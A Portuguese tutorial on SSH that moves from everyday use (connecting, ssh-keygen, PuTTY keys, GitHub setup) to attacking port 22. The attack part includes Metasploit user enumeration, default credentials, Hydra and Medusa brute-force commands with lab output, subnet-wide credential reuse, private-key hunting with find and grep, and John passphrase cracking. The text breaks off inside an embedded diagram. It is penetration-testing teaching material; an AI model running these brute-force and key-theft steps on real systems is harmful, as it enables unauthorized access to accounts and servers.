---
title: "SSH: o que é, comandos, chaves e ataques à porta 22"
description: "SSH explicado com clareza: como se conectar, criar chaves e abrir túneis, depois enumeração, brute force e roubo de chaves na porta 22, e como se defender."
image: /ssh.webp
draft: false
date: 2027-01-01
categories:
  - networking
subcategories:
  - porte
tags:
  - openssh
  - ssh-tunneling
featured: true
slug: ssh
keyword: ssh
ai_label: translated
---
**SSH é o protocolo que permite controlar um computador à distância com uma conexão criptografada, geralmente na porta TCP 22.** Aqui você encontra os comandos para usá-lo no Linux, no macOS e no Windows, depois as técnicas para atacá-lo em laboratório, em CTFs e em testes autorizados, e as configurações que impedem isso.

## O que é SSH e como funciona

SSH é a sigla de **Secure Shell**, “shell seguro”. Ele dá acesso ao terminal de outra máquina como se você estivesse sentado na frente dela. Substituiu o Telnet, que manda tudo em texto puro, inclusive a senha. Hoje também serve para copiar arquivos, publicar código no GitHub e fazer outros serviços passarem por dentro de um canal criptografado.

Do outro lado há um programa escutando, `sshd`, geralmente na porta TCP 22. Em cada conexão acontecem sempre as mesmas coisas, nesta ordem:

![A conexão SSH: primeiro o canal criptografado, depois a prova de quem você é](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDUzOSIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtTZXUgUEMgfCBTZXJ2aWRvciBTU0gmcXVvdDssICZxdW90OzEgJmd0OyAyIHwgQWJyZSBhIGNvbmV4w6NvIG5hIHBvcnRhIDIyJnF1b3Q7LCAmcXVvdDsyICZndDsgMSB8IEluZm9ybWEgYSBzdWEgdmVyc8OjbywgZW0gdGV4dG8gcHVybyZxdW90OywgJnF1b3Q7MiAmZ3Q7IDEgfCBNb3N0cmEgYSBzdWEgY2hhdmUgcMO6YmxpY2EmcXVvdDssICZxdW90OzEgJmd0OyAyIHwgQ29tYmluYSBhcyBjaGF2ZXMgZSBjcmlwdG9ncmFmYSBvIGNhbmFsJnF1b3Q7LCAmcXVvdDsxICZndDsgMiB8IFByb3ZhIHF1ZW0gdm9jw6ogw6kgY29tIHNlbmhhIG91IGNoYXZlJnF1b3Q7LCAmcXVvdDsyICZndDsgMSB8IEFicmUgbyB0ZXJtaW5hbCZxdW90O11dIj4KICA8ZGVmcz4KICAgIDxtYXJrZXIgaWQ9ImFycm93IiB2aWV3Qm94PSIwIDAgMTAgMTAiIHJlZlg9IjkiIHJlZlk9IjUiIG1hcmtlcldpZHRoPSI4IiBtYXJrZXJIZWlnaHQ9IjgiIG9yaWVudD0iYXV0by1zdGFydC1yZXZlcnNlIj4KICAgICAgPHBhdGggZD0iTTAsMCBMMTAsNSBMMCwxMCB6IiBmaWxsPSIjZmZmZmZmIi8+CiAgICA8L21hcmtlcj4KICAgIDxtYXJrZXIgaWQ9ImFycm93UmVkIiB2aWV3Qm94PSIwIDAgMTAgMTAiIHJlZlg9IjkiIHJlZlk9IjUiIG1hcmtlcldpZHRoPSI4IiBtYXJrZXJIZWlnaHQ9IjgiIG9yaWVudD0iYXV0by1zdGFydC1yZXZlcnNlIj4KICAgICAgPHBhdGggZD0iTTAsMCBMMTAsNSBMMCwxMCB6IiBmaWxsPSIjZmYwMTAzIi8+CiAgICA8L21hcmtlcj4KICA8L2RlZnM+CiAgPHJlY3Qgd2lkdGg9IjU2MCIgaGVpZ2h0PSI1MzkiIGZpbGw9IiM2YjAwMDEiLz4KICA8bGluZSB4MT0iMTQ2IiB5MT0iNzUiIHgyPSIxNDYiIHkyPSI1MjciIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8bGluZSB4MT0iNDE0IiB5MT0iNzUiIHgyPSI0MTQiIHkyPSI1MjciIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8cmVjdCB4PSIxMzAuMDk4IiB5PSI4OSIgd2lkdGg9IjI5OS44MDMiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIxMTEiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjEuIEFicmUgYSBjb25leMOjbyBuYSBwb3J0YSAyMjwvdGV4dD4KICA8bGluZSB4MT0iMTQ2IiB5MT0iMTM4IiB4Mj0iNDEwIiB5Mj0iMTM4IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSI4OS44NDUiIHk9IjE2MiIgd2lkdGg9IjM4MC4zMSIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjE4NCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+Mi4gSW5mb3JtYSBhIHN1YSB2ZXJzw6NvLCBlbSB0ZXh0byBwdXJvPC90ZXh0PgogIDxsaW5lIHgxPSI0MTQiIHkxPSIyMTEiIHgyPSIxNTAiIHkyPSIyMTEiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjEzMS4yNTQiIHk9IjIzNSIgd2lkdGg9IjI5Ny40OTIiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIyNTciIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjMuIE1vc3RyYSBhIHN1YSBjaGF2ZSBww7pibGljYTwvdGV4dD4KICA8bGluZSB4MT0iNDE0IiB5MT0iMjg0IiB4Mj0iMTUwIiB5Mj0iMjg0IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSI2OS42MjIiIHk9IjMwOCIgd2lkdGg9IjQyMC43NTYiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIzMzAiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjQuIENvbWJpbmEgYXMgY2hhdmVzIGUgY3JpcHRvZ3JhZmEgbyBjYW5hbDwvdGV4dD4KICA8bGluZSB4MT0iMTQ2IiB5MT0iMzU3IiB4Mj0iNDEwIiB5Mj0iMzU3IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSI3Mi44OTYyIiB5PSIzODEiIHdpZHRoPSI0MTQuMjA4IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iNDAzIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj41LiBQcm92YSBxdWVtIHZvY8OqIMOpIGNvbSBzZW5oYSBvdSBjaGF2ZTwvdGV4dD4KICA8bGluZSB4MT0iMTQ2IiB5MT0iNDMwIiB4Mj0iNDEwIiB5Mj0iNDMwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxODQuMDI2IiB5PSI0NTQiIHdpZHRoPSIxOTEuOTQ3IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iNDc2IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj42LiBBYnJlIG8gdGVybWluYWw8L3RleHQ+CiAgPGxpbmUgeDE9IjQxNCIgeTE9IjUwMyIgeDI9IjE1MCIgeTI9IjUwMyIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMjAiIHk9IjI0IiB3aWR0aD0iMjUyIiBoZWlnaHQ9IjUxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIxNDYiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPlNldSBQQzwvdGV4dD4KICA8cmVjdCB4PSIyODgiIHk9IjI0IiB3aWR0aD0iMjUyIiBoZWlnaHQ9IjUxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSI0MTQiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPlNlcnZpZG9yIFNTSDwvdGV4dD4KPC9zdmc+Cg==)

Dois passos interessam a quem ataca. A versão viaja antes da criptografia, então qualquer um pode lê-la. E a criptografia não ajuda se a senha for fraca ou se a chave tiver caído nas mãos erradas: quase todos os ataques abaixo passam por aí.

### SSH, Telnet, SFTP, TLS e VPN: qual é a diferença?

São nomes que aparecem juntos, mas fazem trabalhos diferentes:

| Nome | Para que serve | Diferença em relação ao SSH |
| --- | --- | --- |
| Telnet | Terminal remoto, porta 23 | Manda tudo em texto puro. Se você o encontrar ativo, desative |
| SFTP | Copiar arquivos | Viaja dentro do SSH: mesma porta e mesmas credenciais |
| TLS (o antigo SSL) e HTTPS | Criptografar sites e aplicações, normalmente na porta 443 | Protege o tráfego de um programa, não dá um terminal |
| VPN | Conectar o seu dispositivo a uma rede inteira | O SSH leva você a uma única máquina, ou a uma porta por meio de um túnel |
| RDP | Área de trabalho remota do Windows, porta 3389 | Mostra a tela, o SSH só o texto |

## Conexão e acesso SSH a partir do Linux, macOS e Windows

O comando é o mesmo em todos os sistemas. Abra o terminal (no Windows, pode ser o Prompt de Comando ou o PowerShell) e digite usuário, arroba e endereço:

```bash
ssh user@server

# Servidor em outra porta
ssh -p 2222 user@server

# Executa um comando e sai
ssh user@server id
```

Na primeira vez o cliente avisa que não conhece o servidor e mostra a impressão digital dele (um código que identifica a chave da máquina). Compare com a que o responsável pelo servidor informar e depois digite `yes`. Se um dia aparecer `REMOTE HOST IDENTIFICATION HAS CHANGED`, a chave mudou: ou o servidor foi reinstalado, ou alguém está no meio. Verifique antes de remover a antiga com `ssh-keygen -R <host>`.

### Ativar o servidor SSH no Ubuntu

Para entrar numa máquina Ubuntu, o servidor precisa estar rodando nela:

```bash
sudo apt install openssh-server

# Verifica a configuração antes de cada reinício
sudo sshd -t
sudo systemctl restart ssh.service
```

`sshd -t` verifica a configuração: se não aparecer nenhum erro, ela está bem escrita. Faça isso sempre antes de reiniciar, porque com um erro o servidor pode não voltar e, se o SSH for o seu único caminho, você fica de fora. A configuração fica em `/etc/ssh/sshd_config` e nos arquivos dentro de `/etc/ssh/sshd_config.d/`.

### SSH no Windows: como ativar o servidor

O Windows já traz cliente e servidor OpenSSH. No Windows Server 2025 o servidor vem instalado e basta iniciá-lo; nas outras versões, primeiro adicione o recurso **Servidor OpenSSH**. No PowerShell como administrador:

```powershell
Start-Service sshd
Set-Service -Name sshd -StartupType 'Automatic'
```

A segunda linha faz o servidor iniciar toda vez que o computador é ligado. Para administrar o Windows sem SSH também existe o WinRM na porta 5985.

## Como gerar uma chave SSH com ssh-keygen e usá-la

Uma chave SSH é um par de arquivos. A **privada** fica no seu computador, a **pública** (a que termina em `.pub`) é copiada para o servidor. Em geral, quem tem a privada entra sem precisar da senha da conta.

```bash
# Cria o par
ssh-keygen -t ed25519

# Copia a chave pública para o servidor
ssh-copy-id user@server
```

Escolha `ed25519`: é curta e rápida. RSA de 4096 bits só faz sentido com sistemas antigos que não a reconhecem. Quando `ssh-keygen` pedir a passphrase (uma senha que protege o arquivo), coloque uma: se roubarem o arquivo, quem pegou ainda precisa adivinhá-la. `ssh-copy-id` adiciona a pública ao arquivo `~/.ssh/authorized_keys` do servidor, a lista de chaves que podem entrar.

No GitHub o par é o mesmo: cole o conteúdo de `id_ed25519.pub` nas configurações da sua conta e teste:

```bash
ssh -T git@github.com
```

Se ele responder com o seu nome de usuário, funcionou. Ele também diz que não oferece um shell, e isso é normal.

### Chaves SSH no Windows: ssh-keygen, PuTTY e PuTTYgen

No Windows o caminho curto é o PowerShell: `ssh-keygen` já vem instalado. Falta só `ssh-copy-id`, então a chave pública é copiada assim:

```powershell
ssh-keygen -t ed25519
type $env:USERPROFILE\.ssh\id_ed25519.pub | ssh user@server "cat >> .ssh/authorized_keys"
```

Se o servidor for outro Windows e o usuário for administrador, a chave vai em `C:\ProgramData\ssh\administrators_authorized_keys`. É um motivo comum para “a chave está certa, mas não entra”.

**PuTTY** é o cliente com janelas. **PuTTYgen** é o programa que cria as chaves dele, em um formato próprio, com extensão `.ppk`. O OpenSSH não lê esse formato, então às vezes é preciso converter. No PuTTYgen carregue o arquivo e exporte no formato OpenSSH pelo menu **Conversions**. No Linux basta um comando:

```bash
# De PuTTY para OpenSSH
puttygen key.ppk -O private-openssh -o id_key

# De OpenSSH para PuTTY
puttygen id_key -o key.ppk
```

Isso também serve nos testes: um arquivo `.ppk` encontrado em uma pasta compartilhada é uma chave privada como qualquer outra.

### O arquivo config para não digitar tudo de novo

Com muitos servidores, vale a pena usar o arquivo `~/.ssh/config`. Com estas linhas basta escrever `ssh web`:

```text
Host web
    HostName 10.10.10.10
    User admin
    Port 2222
    IdentityFile ~/.ssh/id_ed25519
```

Para quem faz um teste autorizado, é um dos primeiros arquivos a ler numa máquina comprometida: ele mostra aonde o usuário pode ir e com qual chave.

### Chave SSH para GitHub e GitLab

Com uma chave SSH você baixa e envia código sem digitar a senha toda vez. Crie o par, adicione-o ao agente (o programa que guarda as chaves abertas) e mostre a parte pública:

```bash
ssh-keygen -t ed25519 -C "you@example.com"

eval "$(ssh-agent -s)"
ssh-add ~/.ssh/id_ed25519

cat ~/.ssh/id_ed25519.pub
```

Copie a linha inteira e cole na sua conta:

- **GitHub**: foto do perfil, **Settings**, **SSH and GPG keys**, **New SSH key**.
- **GitLab**: avatar, **Edit profile**, **Access**, **SSH keys**, **Add new key**.

Depois teste a conexão:

```bash
ssh -T git@github.com
ssh -T git@gitlab.com
```

Se a rede onde você está bloqueia a porta 22, o GitHub também responde na 443. Adicione estas linhas em `~/.ssh/config`:

```text
Host github.com
    Hostname ssh.github.com
    Port 443
    User git
```

Em um penetration test vale o contrário: uma chave encontrada num servidor pode abrir os repositórios da empresa. `ssh -T` com essa chave mostra a qual conta ela pertence, antes mesmo de baixar qualquer coisa.

## Enumeração: o que a porta SSH (22) revela

A enumeração (coletar informações antes de atacar) começa pelo banner, a linha com que o servidor se apresenta. Os exemplos com `127.0.0.1` nesta página vêm de um servidor de laboratório nosso, OpenSSH 9.6p1 no Ubuntu, escutando na porta 2222.

```bash
nc -vn 127.0.0.1 2222
```

```text
SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.20
```

Aqui você lê programa, versão e sistema. Atenção à parte final: Ubuntu e Debian corrigem falhas sem mudar o número do OpenSSH. Um “9.6p1” pode já estar corrigido, então compare a versão completa do pacote com os avisos da distribuição antes de escrever “vulnerável” num relatório.

Depois pergunte ao servidor o que ele aceita. As mesmas verificações são feitas com o [Nmap](/pt/artigos/nmap/) e com o ssh-audit:

```bash
# Versão e chaves do servidor
nmap -sV -sC -p 22 <IP>

# O SSH está escondido em outra porta?
nmap -p- --open <IP>

# Métodos de acesso de um usuário
nmap -p 22 --script ssh-auth-methods --script-args="ssh.user=root" <IP>

# Algoritmos: primeiro a lista simples, depois a que traz a avaliação
nmap -p 22 --script ssh2-enum-algos <IP>
ssh-audit <IP>

# Chave pública do servidor
ssh-keyscan -t ed25519 <IP>
```

A resposta que decide o próximo passo é a de `ssh-auth-methods`:

```text
| ssh-auth-methods:
|   Supported authentication methods:
|     publickey
|     password
|_    keyboard-interactive
```

- **Há `password`**: vale a pena tentar credenciais.
- **Há só `publickey`**: brute force não adianta, é preciso achar uma chave.
- **Há `keyboard-interactive`**: pode ser a senha normal ou um segundo fator; dá para saber tentando entrar.

Se `ssh-keyscan` devolver a mesma chave em dois endereços, você está olhando a mesma máquina ou duas cópias do mesmo disco. Os algoritmos antigos apontados por `ssh-audit` vão para o relatório, mas sozinhos não deixam ninguém entrar.

### Descobrir usuários válidos (CVE-2018-15473)

Até a versão 7.7 inclusive, o OpenSSH responde de forma diferente a uma requisição malformada quando o usuário existe. Com uma lista de nomes você descobre os reais, sem conhecer nenhuma senha. O Metasploit tem o módulo pronto:

```text
msfconsole -q
use auxiliary/scanner/ssh/ssh_enumusers
set RHOSTS 10.10.10.10
set USER_FILE /usr/share/metasploit-framework/data/wordlists/unix_users.txt
run
```

Primeiro coloque na lista um nome inventado: se o módulo disser que ele também existe, o resultado não vale. Nas versões corrigidas os nomes são procurados em outro lugar: site, e-mail, metadados de documentos.

## Credenciais padrão e brute force de senhas

É preciso um servidor que aceite `password`. Antes do brute force (testar senhas uma atrás da outra), teste as de fábrica: bastam poucas tentativas e elas não deixam um rastro de erros.

| Sistema | Usuário | Senha |
| --- | --- | --- |
| Raspberry Pi (imagens antigas) | `pi` | `raspberry` |
| Cisco | `cisco` | `cisco` |
| Máquinas de teste Linux | `root` | `root`, `toor` |

Se não funcionar, passe para uma lista. O Hydra é a escolha comum, o Medusa faz o mesmo trabalho:

```bash
# Um usuário, muitas senhas
hydra -l admin -P passwords.txt -t 4 ssh://<IP>

# O mesmo com o Medusa
medusa -h <IP> -u admin -P passwords.txt -M ssh -t 4

# Alternativas
ncrack -p 22 --user root -P passwords.txt <IP>
legba ssh --username admin --password passwords.txt --target <IP>:22
```

Contra o laboratório, com uma lista de três senhas, o Hydra responde assim:

```text
[2222][ssh] host: 127.0.0.1   login: lab   password: sunshine
1 of 1 target successfully completed, 1 valid password found
```

Mantenha o `-t 4`: com muitas tentativas simultâneas, muitos servidores fecham as conexões e você perde senhas boas sem perceber. Com uma senha só e muitos usuários (`-L users.txt -p`) fala-se em password spraying, que não bloqueia contas individuais.

As versões recentes do OpenSSH também têm um freio automático, **PerSourcePenalties**: recusam por um tempo o endereço que erra demais, sem configurar nada. A 9.6 do nosso laboratório ainda não tem. Se de repente o servidor parar de responder só a você, o motivo costuma ser este, ou o fail2ban.

### A mesma senha em outras máquinas

Uma credencial encontrada deve ser testada no resto da rede incluída no teste: quem administra costuma reutilizar a mesma.

```bash
crackmapexec ssh <SUBNET> -u admin -p <PASSWORD> --continue-on-success
```

O sinal `[+]` indica onde funciona. O CrackMapExec não é mais desenvolvido: o sucessor é o NetExec e o comando começa com `netexec`. Máquinas Unix antigas podem confiar umas nas outras mesmo sem senha, com o rlogin na porta 513.

## Chaves privadas roubadas: encontrar, abrir, usar

Quando o servidor aceita só chaves, procura-se uma chave. Elas aparecem em pastas pessoais, backups, repositórios Git e compartilhamentos abertos, por exemplo num FTP com acesso anônimo. Se você já tem um shell na máquina:

```bash
find / -name authorized_keys 2>/dev/null
find / -name "id_*" 2>/dev/null

# Arquivos com qualquer nome que contenham uma chave privada
grep -lr "PRIVATE KEY" /home /root /opt /var 2>/dev/null
```

O SSH-KeyHunter automatiza essa busca. Com a chave em mãos, verifique se ela está protegida e depois use:

```bash
chmod 600 id_rsa

# Imprime a chave pública só se não houver passphrase
ssh-keygen -y -P '' -f id_rsa

ssh -i id_rsa user@server
```

`ssh-keygen -y` mostra a chave pública quando a privada está sem passphrase; caso contrário responde `incorrect passphrase supplied`. No fim da pública costuma haver um comentário com um nome e uma máquina: é uma boa pista de qual usuário testar. Sem `chmod 600` o cliente ignora a chave, porque outros usuários podem lê-la:

```text
Permissions 0644 for 'id_lab' are too open.
This private key will be ignored.
```

Se houver passphrase, tente adivinhá-la no seu computador, sem tocar no servidor:

```bash
ssh2john id_rsa > id_rsa.hash
john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa.hash
```

`ssh2john` transforma a chave num hash (uma impressão digital da qual só dá para tentar voltar à senha) e o John compara com a lista. Com uma passphrase longa e aleatória você não chega ao fim, e nada disso aparece nos logs do servidor.

### Da chave até root: uma cadeia completa

Em CTFs a porta 22 quase sempre é o segundo passo, não o primeiro:

![Uma cadeia típica de CTF: a chave está em outro lugar, o SSH abre a porta, o sudo leva ao root](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDYyMyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7ZmxvdyZxdW90OywgWyZxdW90OyEgRlRQIGFuw7RuaW1vIHwgTm9zIGJhY2t1cHMgaMOhIHVtYSBjaGF2ZSBwcml2YWRhJnF1b3Q7LCAmcXVvdDshIFBhc3NwaHJhc2UgfCBPIEpvaG4gYSBlbmNvbnRyYSBjb20gdW1hIGxpc3RhIGRlIHBhbGF2cmFzJnF1b3Q7LCAmcXVvdDshIEFjZXNzbyBTU0ggfCBBIGNoYXZlIGFicmUgYSBzZXNzw6NvIGRlIHVtIHVzdcOhcmlvIGNvbXVtJnF1b3Q7LCAmcXVvdDshIHN1ZG8gbWFsIGNvbmZpZ3VyYWRvIHwgVW0gcHJvZ3JhbWEgaW5vZmVuc2l2byByb2RhIGNvbW8gcm9vdCZxdW90OywgJnF1b3Q7ISBSb290IHwgRXNzZSBwcm9ncmFtYSBhYnJlIHVtIHNoZWxsJnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjYyMyIgZmlsbD0iIzZiMDAwMSIvPgogIDxyZWN0IHg9IjI0IiB5PSIyNCIgd2lkdGg9IjUxMiIgaGVpZ2h0PSI4MyIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMjgwIiB5PSI2MiIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyNCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmMDEwMyI+MS4gRlRQIGFuw7RuaW1vPC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iODgiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTkiIGZvbnQtd2VpZ2h0PSI0MDAiIGZpbGw9IiNmZmZmZmYiPk5vcyBiYWNrdXBzIGjDoSB1bWEgY2hhdmUgcHJpdmFkYTwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iMTA3IiB4Mj0iMjgwIiB5Mj0iMTQ1IiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvd1JlZCkiLz4KICA8cmVjdCB4PSIyNCIgeT0iMTQ3IiB3aWR0aD0iNTEyIiBoZWlnaHQ9IjgzIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjE4NSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyNCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmMDEwMyI+Mi4gUGFzc3BocmFzZTwvdGV4dD4KICA8dGV4dCB4PSIyODAiIHk9IjIxMSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOSIgZm9udC13ZWlnaHQ9IjQwMCIgZmlsbD0iI2ZmZmZmZiI+TyBKb2huIGEgZW5jb250cmEgY29tIHVtYSBsaXN0YSBkZSBwYWxhdnJhczwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iMjMwIiB4Mj0iMjgwIiB5Mj0iMjY4IiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvd1JlZCkiLz4KICA8cmVjdCB4PSIyNCIgeT0iMjcwIiB3aWR0aD0iNTEyIiBoZWlnaHQ9IjgzIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjMwOCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyNCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmMDEwMyI+My4gQWNlc3NvIFNTSDwvdGV4dD4KICA8dGV4dCB4PSIyODAiIHk9IjMzNCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOSIgZm9udC13ZWlnaHQ9IjQwMCIgZmlsbD0iI2ZmZmZmZiI+QSBjaGF2ZSBhYnJlIGEgc2Vzc8OjbyBkZSB1bSB1c3XDoXJpbyBjb211bTwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iMzUzIiB4Mj0iMjgwIiB5Mj0iMzkxIiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvd1JlZCkiLz4KICA8cmVjdCB4PSIyNCIgeT0iMzkzIiB3aWR0aD0iNTEyIiBoZWlnaHQ9IjgzIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjQzMSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyNCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmMDEwMyI+NC4gc3VkbyBtYWwgY29uZmlndXJhZG88L3RleHQ+CiAgPHRleHQgeD0iMjgwIiB5PSI0NTciIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTkiIGZvbnQtd2VpZ2h0PSI0MDAiIGZpbGw9IiNmZmZmZmYiPlVtIHByb2dyYW1hIGlub2ZlbnNpdm8gcm9kYSBjb21vIHJvb3Q8L3RleHQ+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjQ3NiIgeDI9IjI4MCIgeTI9IjUxNCIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3dSZWQpIi8+CiAgPHJlY3QgeD0iMjQiIHk9IjUxNiIgd2lkdGg9IjUxMiIgaGVpZ2h0PSI4MyIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMjgwIiB5PSI1NTQiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjQiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZjAxMDMiPjUuIFJvb3Q8L3RleHQ+CiAgPHRleHQgeD0iMjgwIiB5PSI1ODAiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTkiIGZvbnQt